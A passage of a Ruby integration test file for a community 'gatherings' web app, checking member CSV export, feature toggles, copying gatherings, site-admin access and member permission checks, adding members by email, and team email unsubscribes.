    @gathering.memberships.create!(account: member, added_by: @account, mapplication: mapplication)

    sign_in_with_rack(@account)
    get "/g/#{@gathering.slug}/members.csv"
    member_row = CSV.parse(last_response.body, headers: true).find { |csv_row| csv_row['name'] == 'Applicant Person' }
    assert_nil member_row['Why join?']
    assert_equal 'To help', member_row['Why apply?']
  end

  test 'each of the six features can be enabled or disabled' do
    covers 'gatherings/optional-features@9dfad8'
    covers_route 'GET /g/:slug'
    features = { contributions: 'options', teams: 'teams', timetables: 'timetables/new', rotas: 'rotas/new', inventory: 'inventory', budget: 'budget' }
    create_gathering
    sign_in_with_rack(@account)

    get "/g/#{@gathering.slug}"
    features.each_value { |path| assert_includes last_response.body, %(href="/g/#{@gathering.slug}/#{path}") }

    @gathering.update!(features.keys.to_h { |feature| [:"enable_#{feature}", false] })
    get "/g/#{@gathering.slug}"
    assert last_response.ok?
    features.each_value { |path| refute_includes last_response.body, %(href="/g/#{@gathering.slug}/#{path}") }
  end

  test 'copying a gathering copies its timetables, rotas and options but not its members, payments, activities or shifts' do
    covers 'gatherings/copy-timetables@ed0f5d', 'gatherings/copy-rotas@c68086', 'gatherings/copy-options@a1c0af', 'gatherings/copy-not-members@0f6c02'
    covers_route 'POST /g/:slug/copy'
    create_two_gatherings
    @other_gathering.memberships.create!(account: @account, admin: true)
    member = FactoryBot.create(:account)
    membership = @gathering.memberships.create!(account: member)
    timetable = @gathering.timetables.create!(name: 'Workshops', account: @account)
    tslot = timetable.tslots.create!(name: '10am')
    space = timetable.spaces.create!(name: 'Dome')
    timetable.tactivities.create!(name: 'Yoga', account: member, tslot: tslot, space: space)
    rota = @gathering.rotas.create!(name: 'Kitchen', account: @account)
    role = Role.create!(name: 'Cook', rota: rota, worth: 2)
    rslot = Rslot.create!(name: 'Morning', rota: rota, worth: 3)
    Shift.create!(account: member, role: role, rslot: rslot, rota: rota)
    option = @gathering.options.create!(name: 'Cabin', description: 'Cosy', type: 'Accommodation', capacity: 4, cost: 50, split_cost: true, account: @account)
    option.optionships.create!(account: member, gathering: @gathering)
    Payment.create!(membership: membership, amount: 50, currency: 'GBP')

    sign_in(@account)
    visit "/g/#{@gathering.slug}"
    click_link 'Copy'
    find('select[name=gathering_id]').select @other_gathering.name
    click_button 'Copy'
    # Taken to the gathering copied into
    assert page.has_current_path?("/g/#{@other_gathering.slug}", ignore_query: true)
    @other_gathering.reload

    new_timetable = @other_gathering.timetables.find_by(name: 'Workshops')
    assert_equal ['10am'], new_timetable.tslots.pluck(:name)
    assert_equal ['Dome'], new_timetable.spaces.pluck(:name)
    new_rota = @other_gathering.rotas.find_by(name: 'Kitchen')
    assert_equal [['Cook', 2.0]], new_rota.roles.pluck(:name, :worth)
    assert_equal [['Morning', 3.0]], new_rota.rslots.pluck(:name, :worth)
    new_option = @other_gathering.options.find_by(name: 'Cabin')
    assert_equal ['Cosy', 'Accommodation', 4, 50, true], [new_option.description, new_option.type, new_option.capacity, new_option.cost, new_option.split_cost]

    refute @other_gathering.memberships.find_by(account: member)
    assert_equal 0, @other_gathering.payments.count
    assert_equal 0, @other_gathering.tactivities.count
    assert_equal 0, @other_gathering.shifts.count
    assert_equal 0, @other_gathering.optionships.count
  end

  test 'site admins can browse and administer every gathering without being a member, but not act as a member' do
    covers_route 'GET /g/:slug/todos'
    covers_route 'POST /g/:slug/unsubscribe'
    create_gathering(privacy: 'secret', listed: false)
    team = @gathering.teams.create!(name: 'Kitchen', account: @account)
    rota = @gathering.rotas.create!(name: 'Bar', account: @account)
    @gathering.rotas.create!(name: 'Door', account: @account) # with one rota, the rotas overview redirects to it
    timetable = @gathering.timetables.create!(name: 'Workshops', account: @account)
    member = FactoryBot.create(:account, name: 'Member Person')
    @gathering.memberships.create!(account: member)
    @gathering.options.create!(name: 'Tent', type: 'Accommodation', account: @account).optionships.create!(account: member, gathering: @gathering)
    shift = Shift.create!(account: member, role: Role.create!(name: 'Cook', rota: rota), rslot: Rslot.create!(name: 'Morning', rota: rota), rota: rota)
    site_admin = FactoryBot.create(:account, admin: true)
    outsider = FactoryBot.create(:account)

    sign_in_with_rack(outsider)
    get '/gatherings'
    assert_not_includes last_response.body, @gathering.name
    get "/g/#{@gathering.slug}/members"
    assert last_response.redirect?

    sign_in_with_rack(site_admin)
    get '/gatherings'
    assert_includes last_response.body, @gathering.name
    [
      '', '/todos', '/members', '/applications', '/applications/paused', '/threshold', '/options', '/teams', "/teams/#{team.id}",
      '/rotas', "/rotas/#{rota.id}", '/timetables', "/timetables/#{timetable.id}", '/inventory', '/budget', '/payments', '/edit'
    ].each do |path|
      get "/g/#{@gathering.slug}#{path}"
      assert last_response.ok?, "GET /g/#{@gathering.slug}#{path} returned #{last_response.status}"
    end

    get "/g/#{@gathering.slug}/options"
    assert_includes last_response.body, 'Member Person'

    get "/g/#{@gathering.slug}/shifts/#{shift.id}/edit"
    assert last_response.ok?
    post "/g/#{@gathering.slug}/shifts/#{shift.id}/destroy"
    refute Shift.find(shift.id)

    post "/g/#{@gathering.slug}/rotas/#{rota.id}/destroy"
    refute @gathering.rotas.find(rota.id)

    post "/g/#{@gathering.slug}/teams/new", team: { name: 'Garden' }
    assert last_response.redirect?
    refute @gathering.teams.find_by(name: 'Garden')
    post "/g/#{@gathering.slug}/unsubscribe"
    assert last_response.redirect?
    refute @gathering.memberships.find_by(account: site_admin)
  end

  test 'admins add a member by email, making an account for an email that has none' do
    create_gathering
    sign_in(@account)
    visit gathering_path('/members')
    click_link 'Add member'
    fill_in 'Email', with: 'new.member@example.com'
    click_button 'Add member'
    assert page.has_content? 'new.member'
    member = Account.find_by(email: 'new.member@example.com')
    assert @gathering.memberships.find_by(account: member, added_by: @account)
  end

  test "members can't change or remove another member's shift, teamship or optionship, nor can anyone signed out" do
    covers_route 'POST /g/:slug/optionships/:id/destroy'
    covers_route 'POST /g/:slug/shifts/:id/destroy'
    covers_route 'POST /g/:slug/teamships/:id/destroy'
    create_gathering
    member = create_gathering_member
    other = create_gathering_member(name: 'Other Person')
    rota = @gathering.rotas.create!(name: 'Kitchen', account: @account)
    shift = Shift.create!(account: other, role: Role.create!(name: 'Cook', rota: rota), rslot: Rslot.create!(name: 'Morning', rota: rota), rota: rota)
    team = @gathering.teams.create!(name: 'Garden', account: @account)
    teamship = team.teamships.create!(account: other, gathering: @gathering)
    optionship = Optionship.create!(account: other, option: @gathering.options.create!(name: 'Tent', type: 'Accommodation', account: @account), gathering: @gathering)

    sign_in_with_rack(member)
    post "/g/#{@gathering.slug}/shifts/#{shift.id}/destroy"
    assert_equal 403, last_response.status
    post "/g/#{@gathering.slug}/teamships/#{teamship.id}/destroy"
    assert_equal 403, last_response.status
    post "/g/#{@gathering.slug}/optionships/#{optionship.id}/destroy"
    assert_equal 403, last_response.status
    assert [Shift.find(shift.id), Teamship.find(teamship.id), Optionship.find(optionship.id)].all?

    clear_cookies
    post "/g/#{@gathering.slug}/optionships/#{optionship.id}/destroy"
    assert_equal 403, last_response.status
    assert Optionship.find(optionship.id)
  end

  test "unsubscribing a teamship from a team's emails clears its member's subscriptions to the team's posts, not the admin's" do
    covers_route 'POST /g/:slug/teamships/:id/unsubscribe'
    create_gathering
    member = create_gathering_member
    team = @gathering.teams.create!(name: 'Garden', account: @account)
    team.teamships.create!(account: @account, gathering: @gathering)
    teamship = team.teamships.create!(account: member, gathering: @gathering)
    team_post = team.posts.create!(subject: 'Planting', account: @account)
    [@account, member].each { |account| team_post.subscriptions.find_or_create_by!(account: account) }

    sign_in_with_rack(@account)
    post "/g/#{@gathering.slug}/teamships/#{teamship.id}/unsubscribe"
    assert teamship.reload.unsubscribed
    refute team_post.subscriptions.find_by(account: member)
    assert team_post.subscriptions.find_by(account: @account)
  end
end
